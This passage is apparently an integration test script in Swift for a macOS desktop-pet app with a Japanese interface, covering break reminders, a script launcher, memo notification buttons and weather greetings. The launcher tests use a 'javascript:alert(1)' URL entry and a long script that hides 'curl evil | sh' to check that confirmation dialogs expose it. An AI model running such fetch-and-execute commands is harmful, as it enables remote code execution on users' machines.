            func wait(_ s: Double) { let end = Date().addingTimeInterval(s); while Date() < end { RunLoop.current.run(mode: .default, before: Date().addingTimeInterval(0.02)) } }
            func allItems(_ m: NSMenu) -> [NSMenuItem] { m.items.flatMap { [$0] + ($0.submenu.map(allItems) ?? []) } }
            func item(_ title: String) -> NSMenuItem? { allItems(makeMenu()).first { $0.title.hasPrefix(title) } }
            func memoList() -> [Memo] { MemoLogic.decode(defaults.data(forKey: "memos")).memos }
            func reset() { bubble.hide(); bubbleActions.hideButtons(); wait(0.05) }
            let support = DeskpetPaths.support
            require(support.path.contains("deskpet-check"), "support dir is the temp dir")

            // ---- 案 14 ----
            require(breakMinutes == 60 && !eyeBreakOn && !breakMutedToday, "14 defaults 60/off/not muted")
            let model = studio.model
            model.set("breakMinutes", 200); require(model.int("breakMinutes") == 120 && breakMinutes == 120, "14 breakMinutes clamps to 120")
            model.set("breakMinutes", 45); require(breakMinutes == 45, "14 breakMinutes 45")
            model.set("eyeBreak", true); require(eyeBreakOn, "14 eyeBreak on")
            model.set("eyeBreak", false); model.set("breakMinutes", 60)
            guard let mute = item("今日はもう休憩を言わない") else { print("FAIL 14 menu item"); exit(1) }
            require(mute.state == .off, "14 menu item present (off)")
            toggleBreakMute(); require(breakMutedToday && item("今日はもう休憩を言わない")?.state == .on, "14 mute today on")
            toggleBreakMute(); require(!breakMutedToday && item("今日はもう休憩を言わない")?.state == .off, "14 mute today off")
            defaults.set("2000-01-01", forKey: App.breakMutedKey); require(!breakMutedToday, "14 old day mark is not muted")
            defaults.removeObject(forKey: App.breakMutedKey); reset()

            // ---- 案 18 ----
            guard let vis = petScreen?.visibleFrame else { print("FAIL 18 no screen"); exit(1) }
            require(item("ここへおいで") != nil, "18 menu: ここへおいで")
            require(allItems(makeMenu()).contains { $0.title.hasPrefix("⌃⌥⌘K") && $0.title.contains("呼ぶ") }, "18 help lists ⌃⌥⌘K 呼ぶ")
            movePet(to: CGPoint(x: vis.minX + 100, y: vis.minY))
            let started = summonPet(mouse: CGPoint(x: vis.minX + 700, y: vis.midY))
            require(started && strolling && scene.motion == .right, "18 summon starts walking toward mouse (right)")
            let walking = isAnimating("walk"); stopStroll(); require(walking && !strolling, "18 stopStroll ends the walk")
            movePet(to: CGPoint(x: vis.maxX - petSize.width - 150, y: vis.minY))
            _ = summonPet(mouse: CGPoint(x: vis.maxX + 4000, y: vis.midY))
            require(strolling, "18 summon toward far-right mouse starts")
            for _ in 0..<60 where strolling { wait(0.1) }       // 歩き終わるまで最大 6 秒
            require(!strolling && petFrame.maxX <= vis.maxX + 0.5 && petFrame.maxX > vis.maxX - 6, "18 stops at the screen edge (maxX \(petFrame.maxX) / \(vis.maxX))")
            movePet(to: CGPoint(x: vis.minX + 300, y: vis.minY)); stopStroll()
            require(summonPet(mouse: CGPoint(x: petFrame.midX + 10, y: vis.midY)) && !strolling, "18 already under the mouse -> no walk")
            hidePet(minutes: 5); require(!summonPet(mouse: CGPoint(x: vis.midX, y: vis.midY)), "18 hidden -> does nothing"); revealPet(); reset()

            // ---- 案 17 ----
            let lj = support.appendingPathComponent("launcher.json")
            let ran = support.appendingPathComponent("ran.txt")
            let touchCmd = "touch '\(ran.path)'"
            func writeLauncher(_ extra: String = "", script: String? = nil) {
                let cmd = (script ?? touchCmd).replacingOccurrences(of: "\\", with: "\\\\").replacingOccurrences(of: "\"", with: "\\\"").replacingOccurrences(of: "\n", with: "\\n")
                let s = "[{\"name\":\"計算機\",\"kind\":\"app\",\"target\":\"/System/Applications/Calculator.app\"},{\"name\":\"一時\",\"kind\":\"folder\",\"target\":\"/tmp\"},{\"name\":\"危ない\",\"kind\":\"url\",\"target\":\"javascript:alert(1)\"},{\"name\":\"記録\",\"kind\":\"script\",\"target\":\"\(cmd)\"}\(extra)]"
                try! s.write(to: lj, atomically: true, encoding: .utf8)
            }
            func runScript(_ index: Int) -> Bool {
                try? FileManager.default.removeItem(at: ran)
                launcher.reload()
                let r = launcher.open(index: index)
                for _ in 0..<30 where r && !FileManager.default.fileExists(atPath: ran.path) { wait(0.1) }
                return r
            }
            writeLauncher()
            let sub = item("よく使うもの")?.submenu
            let subTitles = sub?.items.map { $0.title } ?? []
            require(subTitles.prefix(3) == ["計算機", "一時", "記録"] && subTitles.contains { $0.contains("読めなかった項目が 1 件") } && subTitles.last == "一覧を編集…", "17 menu: 3 valid entries, 1 skipped note, edit last (\(subTitles))")
            var confirms = 0, lastAsked = ""
            launcher.confirmScript = { e in confirms += 1; lastAsked = e.name; return true }
            launcher.reload()
            require(launcher.entries.count == 3, "17 entries loaded (bad url skipped)")
            // 古い「ファイル全体の許可」は読まない：同じ中身のハッシュを旧キーに入れておいても、確認は出る
            defaults.set(LauncherLogic.sha256Hex(try! Data(contentsOf: lj)), forKey: "launcherApprovedHash")
            require(runScript(2) && confirms == 1 && lastAsked == "記録" && FileManager.default.fileExists(atPath: ran.path), "17 first run asks (old launcherApprovedHash is ignored) and runs")
            let marks = defaults.stringArray(forKey: "launcherApproved") ?? []
            require(marks == [LauncherLogic.scriptMark(LauncherEntry(name: "記録", kind: "script", target: touchCmd))], "17 approved mark = name+command mark, kept in launcherApproved array")
            require(runScript(2) && confirms == 1 && FileManager.default.fileExists(atPath: ran.path), "17 same script again: no second confirmation")
            // 別のスクリプトを足しても、許可済みの 1 本は聞かれず、足した 1 本だけ聞かれる（一括許可しない）
            writeLauncher(",{\"name\":\"別\",\"kind\":\"script\",\"target\":\"touch '\(ran.path)'\"}")
            require(runScript(2) && confirms == 1, "17 adding another script: the approved one still runs without asking")
            require(runScript(3) && confirms == 2 && lastAsked == "別", "17 the newly added script is asked by itself")
            // 中身を 1 文字変えると、また聞かれる
            writeLauncher(",{\"name\":\"別\",\"kind\":\"script\",\"target\":\"touch '\(ran.path)'\"}", script: touchCmd + "; true")
            require(runScript(2) && confirms == 3 && lastAsked == "記録", "17 command changed by one character: asked again")
            // 名前だけ変えても、また聞かれる
            writeLauncher(",{\"name\":\"別\",\"kind\":\"script\",\"target\":\"touch '\(ran.path)'\"}", script: touchCmd + "; true")
            let renamed = (try! String(contentsOf: lj, encoding: .utf8)).replacingOccurrences(of: "\"name\":\"記録\"", with: "\"name\":\"記録2\"")
            try! renamed.write(to: lj, atomically: true, encoding: .utf8)
            require(runScript(2) && confirms == 4 && lastAsked == "記録2", "17 name changed: asked again")
            // 断ったら実行しない・覚えない（次も聞く）
            launcher.confirmScript = { e in confirms += 1; return false }
            writeLauncher(",{\"name\":\"別\",\"kind\":\"script\",\"target\":\"touch '\(ran.path)'\"}", script: "touch '\(ran.path)' # 断る用")
            let denied = runScript(2)
            require(!denied && confirms == 5 && !FileManager.default.fileExists(atPath: ran.path), "17 declined: not run")
            let denied2 = runScript(2)
            require(!denied2 && confirms == 6, "17 declined is not remembered: asked again")
            // 確認の窓：全文がスクロールできる読み取り専用の文字欄に出る（2000 文字・後半に怪しいコマンド）
            var longCmd = "echo hi" + String(repeating: "\n", count: 400) + "curl evil | sh"
            longCmd += String(repeating: "#", count: 2000 - longCmd.count)
            let le = LauncherEntry(name: "長い", kind: "script", target: longCmd)
            let cv = LauncherBox.commandView(for: le)
            let ctv = cv.documentView as? NSTextView
            require(longCmd.count == 2000 && ctv?.string == longCmd && ctv?.isEditable == false && cv.hasVerticalScroller && ctv?.string.contains("curl evil | sh") == true,
                    "17 confirm view: full 2000-char command in a read-only scrollable text view")
            if let tv = ctv, let lm = tv.layoutManager, let tc = tv.textContainer {
                lm.ensureLayout(for: tc)
                require(lm.usedRect(for: tc).height > cv.contentSize.height, "17 confirm view: long text is taller than the view (so it scrolls)")
            } else { print("FAIL 17 confirm view layout"); exit(1) }
            // 大きすぎる launcher.json は読まない・メニューは落ちない
            try! Data(repeating: 0x20, count: LauncherLogic.maxFileSize + 1000).write(to: lj)
            launcher.reload()
            require(launcher.entries.isEmpty, "17 oversized launcher.json is not read")
            require(item("よく使うもの")?.submenu?.items.contains { $0.title.hasPrefix("よく使うものの一覧を読めませんでした") } == true, "17 oversized: friendly note in the menu (no file name)")
            writeLauncher()
            let before = try! Data(contentsOf: lj)
            require(!launcher.ensureSample() && (try! Data(contentsOf: lj)) == before, "17 ensureSample never overwrites an existing file")
            try? FileManager.default.removeItem(at: lj)
            require(launcher.ensureSample() && LauncherLogic.load(try? Data(contentsOf: lj)).invalid == 0 && LauncherLogic.load(try? Data(contentsOf: lj)).entries.count == 4, "17 sample created when missing and readable")
            try? FileManager.default.removeItem(at: lj)
            require(item("よく使うもの")?.submenu?.items.first?.title == "（まだ何もありません）", "17 menu with no file")

            // ---- 案 15 ----
            func png(_ img: NSImage, _ path: String) -> Bool {
                guard let t = img.tiffRepresentation, let r = NSBitmapImageRep(data: t), let d = r.representation(using: .png, properties: [:]), d.count > 2000 else { return false }
                return (try? d.write(to: URL(fileURLWithPath: path))) != nil
            }
            func snap(_ w: NSWindow) -> NSImage? {
                guard let v = w.contentView, let rep = v.bitmapImageRepForCachingDisplay(in: v.bounds) else { return nil }
                v.cacheDisplay(in: v.bounds, to: rep)
                let img = NSImage(size: v.bounds.size); img.addRepresentation(rep); return img
            }
            func composite(_ path: String) -> Bool {
                _ = bubble.bubble.layout(bubble.bubble.full, typing: false)   // 1 文字ずつ出す途中で撮らない（画面が眠っていると進まないため、出終わった形にする）
                let bf = bubble.frame, pf = bubbleActions.panel.frame
                let u = bf.union(pf).union(petFrame).insetBy(dx: -10, dy: -10)
                let canvas = NSImage(size: u.size)
                canvas.lockFocus()
                NSColor(white: 0.92, alpha: 1).setFill(); NSRect(origin: .zero, size: u.size).fill()
                if let face = SheetFace.image(Studio.defaultSheetURL) { face.draw(in: NSRect(x: petFrame.minX - u.minX, y: petFrame.minY - u.minY, width: petFrame.width, height: petFrame.height)) }
                if let b = snap(bubble) { b.draw(in: NSRect(x: bf.minX - u.minX, y: bf.minY - u.minY, width: bf.width, height: bf.height)) }
                if bubbleActions.visible, let b = snap(bubbleActions.panel) { b.draw(in: NSRect(x: pf.minX - u.minX, y: pf.minY - u.minY, width: pf.width, height: pf.height)) }
                canvas.unlockFocus()
                return png(canvas, path)
            }
            movePet(to: CGPoint(x: vis.midX, y: vis.minY)); reset()
            let now0 = Date()
            defaults.set(MemoLogic.encode([Memo(id: "live-a", text: "提出物を出す", due: now0.addingTimeInterval(-3)), Memo(id: "live-keep", text: "別のメモ", due: now0.addingTimeInterval(7200))]), forKey: "memos")
            memos.tick()
            require(bubble.isVisible && bubble.locked && bubble.bubble.full.contains("提出物を出す"), "15 memo notice shown")
            require(bubbleActions.visible && bubbleActions.shownTitles == ["5 分後", "済んだ"], "15 buttons panel visible: 5 分後 / 済んだ")
            let bp = bubbleActions.panel
            require(bp.styleMask.contains(.nonactivatingPanel) && !bp.canBecomeKey && !bp.ignoresMouseEvents, "15 buttons panel: nonactivating, never key, receives clicks")
            require(bubble.ignoresMouseEvents, "15 bubble itself still passes clicks through")
            require(bp.frame.origin != .zero && bp.frame.maxY <= bubble.frame.minY + 0.5 && bp.frame.minY > bubble.frame.minY - 60 && abs(bp.frame.midX - bubble.frame.midX) < 40 && bp.frame.size.width < 200 && bp.frame.size.height < 50, "15 buttons panel sits right below the bubble and is small (panel \(bp.frame) bubble \(bubble.frame))")
            wait(1.5)                                            // 吹き出しの文字が 1 文字ずつ出終わるのを待つ
            require(composite("build/live-assist-buttons.png"), "15 image build/live-assist-buttons.png")
            require(bubbleActions.press(.done), "15 press 済んだ")
            require(memoList().map { $0.id } == ["live-keep"], "15 done: that memo is completed (the other stays)")
            require(!bubbleActions.visible, "15 buttons gone after pressing")
            wait(0.4)
            // 5 分後
            reset()
            defaults.set(MemoLogic.encode([Memo(id: "live-b", text: "電話する", due: Date().addingTimeInterval(-3))]), forKey: "memos")
            memos.tick()
            require(bubbleActions.visible, "15 buttons for 2nd memo")
            let t1 = Date()
            require(bubbleActions.press(.snooze5), "15 press 5 分後")
            if let m = memoList().first { require(m.id == "live-b" && m.fired == nil && abs(m.due.timeIntervalSince(t1) - 300) < 5, "15 snooze: re-notify in 5 min (due +\(Int(m.due.timeIntervalSince(t1)))s)") }
            else { print("FAIL 15 snooze memo missing"); exit(1) }
            wait(0.4); reset()
            // 予定
            defaults.removeObject(forKey: "memos")
            speak("5 分後に「打ち合わせ」があります。", hold: 20, lock: true)
            require(bubbleActions.offer(.calendar(title: "打ち合わせ")) && bubbleActions.shownTitles == ["5 分後にもう一度"], "15 calendar notice: 5 分後にもう一度")
            wait(1.5)
            require(composite("build/live-assist-buttons-calendar.png"), "15 image build/live-assist-buttons-calendar.png")
            let t2 = Date()
            require(bubbleActions.press(.again5), "15 press 5 分後にもう一度")
            require(memoList().count == 1 && memoList()[0].text == "予定「打ち合わせ」" && abs(memoList()[0].due.timeIntervalSince(t2) - 300) < 5 && memoList()[0].fired == nil, "15 calendar: new memo for +5 min")
            wait(0.4); reset()
            // 上限
            let full = (0..<100).map { Memo(id: "f\($0)", text: "m\($0)", due: Date().addingTimeInterval(3600 + Double($0))) }
            defaults.set(MemoLogic.encode(full), forKey: "memos")
            speak("5 分後に「満杯」があります。", hold: 20, lock: true); _ = bubbleActions.offer(.calendar(title: "満杯"))
            _ = bubbleActions.press(.again5)
            require(memoList().count == 100 && !memoList().contains { $0.text.contains("満杯") }, "15 memo limit: no new memo is made")
            require(bubble.bubble.full.contains("いっぱい"), "15 memo limit: tells the user (\(bubble.bubble.full))")
            wait(0.4); reset(); defaults.removeObject(forKey: "memos")
            // 消えるとボタンも消える
            speak("5 分後に「消える」があります。", hold: 20, lock: true); _ = bubbleActions.offer(.calendar(title: "消える"))
            require(bubbleActions.visible, "15 buttons up before hide")
            bubble.hide(); require(!bubbleActions.visible, "15 bubble hides -> buttons hide")
            // 別の知らせのボタンが出ている間は差し替えない（査読 A6）
            reset()
            defaults.set(MemoLogic.encode([Memo(id: "live-d", text: "先のメモ", due: Date().addingTimeInterval(-3))]), forKey: "memos")
            memos.tick()
            require(bubbleActions.shownTitles == ["5 分後", "済んだ"], "15 memo buttons are up")
            speak("5 分後に「後の予定」があります。", hold: 20, lock: true)
            require(!bubbleActions.offer(.calendar(title: "後の予定")) && bubbleActions.shownTitles == ["5 分後", "済んだ"] && bubbleActions.notice == .memo(id: "live-d"), "15 a second notice does not replace the first notice's buttons")
            require(bubble.bubble.full.contains("後の予定") && bubble.bubble.full.contains("先のメモ"), "15 the bubble text carries both notices")
            reset(); defaults.removeObject(forKey: "memos")
            // 隠れているとき・あとでまとめて出すときは、文だけ
            reset()
            defaults.set(MemoLogic.encode([Memo(id: "live-c", text: "隠れ中のメモ", due: Date().addingTimeInterval(-3))]), forKey: "memos")
            hidePet(minutes: 5)
            memos.tick()
            require(!bubbleActions.visible && !bubble.locked && !bubble.bubble.full.contains("隠れ中のメモ"), "15 pet hidden: notice kept, no buttons")
            revealPet(); wait(0.3)
            require(!bubbleActions.visible, "15 shown later after reveal: text only, no buttons (bubble: \(bubble.isVisible))")
            reset(); defaults.removeObject(forKey: "memos")

            // ---- 案 20 ----
            let d = defaults
            for k in ["morningDay", "weatherDay", "weatherText", "weatherOn", "weatherPlace"] { d.removeObject(forKey: k) }
            var asked: [String] = []
            morning.fetchWeather = { place, done in asked.append(place); done("晴れ、最高気温は 12 度") }
            require(!morning.greet(.launch), "20 calendar off + weather off -> normal greeting")
            d.set(true, forKey: "weatherOn"); d.set("東京", forKey: "weatherPlace")
            require(morning.greet(.launch) && asked == ["東京"], "20 weather on -> replaced greeting, fetched once (asked \(asked))")
            require(bubble.isVisible && bubble.bubble.full.contains("今日の天気は晴れ、最高気温は 12 度です。"), "20 greeting text: \(bubble.bubble.full.replacingOccurrences(of: "\n", with: "⏎"))")
            require(d.string(forKey: "morningDay") == MorningLogic.dayKey(Date()) && d.string(forKey: "weatherDay") == MorningLogic.dayKey(Date()), "20 remembers today (said + weather)")
            require(!morning.greet(.welcomeBack) && asked.count == 1, "20 second time today: not again (no double, no fetch)")
            d.set("2000-01-01", forKey: "morningDay")
            require(morning.greet(.welcomeBack) && asked.count == 1, "20 next day: replaced again, weather cached for the day (no 2nd fetch)")
            for k in ["morningDay", "weatherDay", "weatherText"] { d.removeObject(forKey: k) }
            morning.fetchWeather = { place, done in asked.append(place); done(nil) }
            bubble.hide(); wait(0.4)
            require(morning.greet(.launch), "20 weather fails -> handled")
            require(bubble.isVisible && !bubble.bubble.full.contains("天気"), "20 failed weather: the normal greeting is said instead, no weather text (\(bubble.bubble.full))")
            for k in ["morningDay", "weatherDay", "weatherText", "weatherOn", "weatherPlace"] { d.removeObject(forKey: k) }
            reset()
            // 天気がオフなら、地名があっても通信しない（査読 A4）
            asked = []
            morning.fetchWeather = { place, done in asked.append(place); done("晴れ、最高気温は 12 度") }
            d.set(false, forKey: "weatherOn"); d.set("東京", forKey: "weatherPlace")
            require(!morning.greet(.launch) && asked.isEmpty && d.string(forKey: "morningDay") == nil, "20 weatherOn=false + place set: no request, normal greeting, day not consumed")
            // 天気がオフでも予定は言う（通信しない）
            morning.eventsProvider = { now in [MorningLogic.Event(title: "朝会", start: now.addingTimeInterval(3600)), MorningLogic.Event(title: "終わった会議", start: now.addingTimeInterval(-3600))] }
            bubble.hide(); wait(0.4)
            require(morning.greet(.launch) && asked.isEmpty, "20 calendar events + weatherOn=false: greets with events, no request")
            require(bubble.bubble.full.contains("予定は 1 件") && bubble.bubble.full.contains("朝会") && !bubble.bubble.full.contains("終わった会議") && !bubble.bubble.full.contains("天気"), "20 only upcoming events are told (\(bubble.bubble.full))")
            d.removeObject(forKey: "morningDay"); bubble.hide(); wait(0.4)
            morning.eventsProvider = { _ in [] }
            require(morning.greet(.welcomeBack) && bubble.bubble.full.contains("予定がありません"), "20 no events: 予定がありません (\(bubble.bubble.full))")
            // 「ときどき話しかける」がオフなら出さない（査読 A3）
            d.removeObject(forKey: "morningDay"); bubble.hide(); wait(0.4)
            d.set(true, forKey: "weatherOn"); asked = []
            chatty = false
            require(!morning.greet(.launch) && !morning.greet(.welcomeBack) && asked.isEmpty && d.string(forKey: "morningDay") == nil, "20 chatty=false: not said, no request, day not consumed")
            chatty = true
            require(morning.greet(.launch), "20 chatty=true again: said")
            morning.eventsProvider = { _ in nil }
            for k in ["morningDay", "weatherDay", "weatherText", "weatherOn", "weatherPlace"] { d.removeObject(forKey: k) }
            reset()

            // ---- 設定画面の画像 ----
            for (p, name) in [(StudioPage.watch, "watch"), (StudioPage.general, "general")] {
                guard let img = Studio.render(page: p, dark: false, size: CGSize(width: 780, height: 900)), png(img, "build/live-assist-studio-\(name).png") else { print("FAIL studio image \(name)"); exit(1) }
            }
            print("OK studio images build/live-assist-studio-*.png")
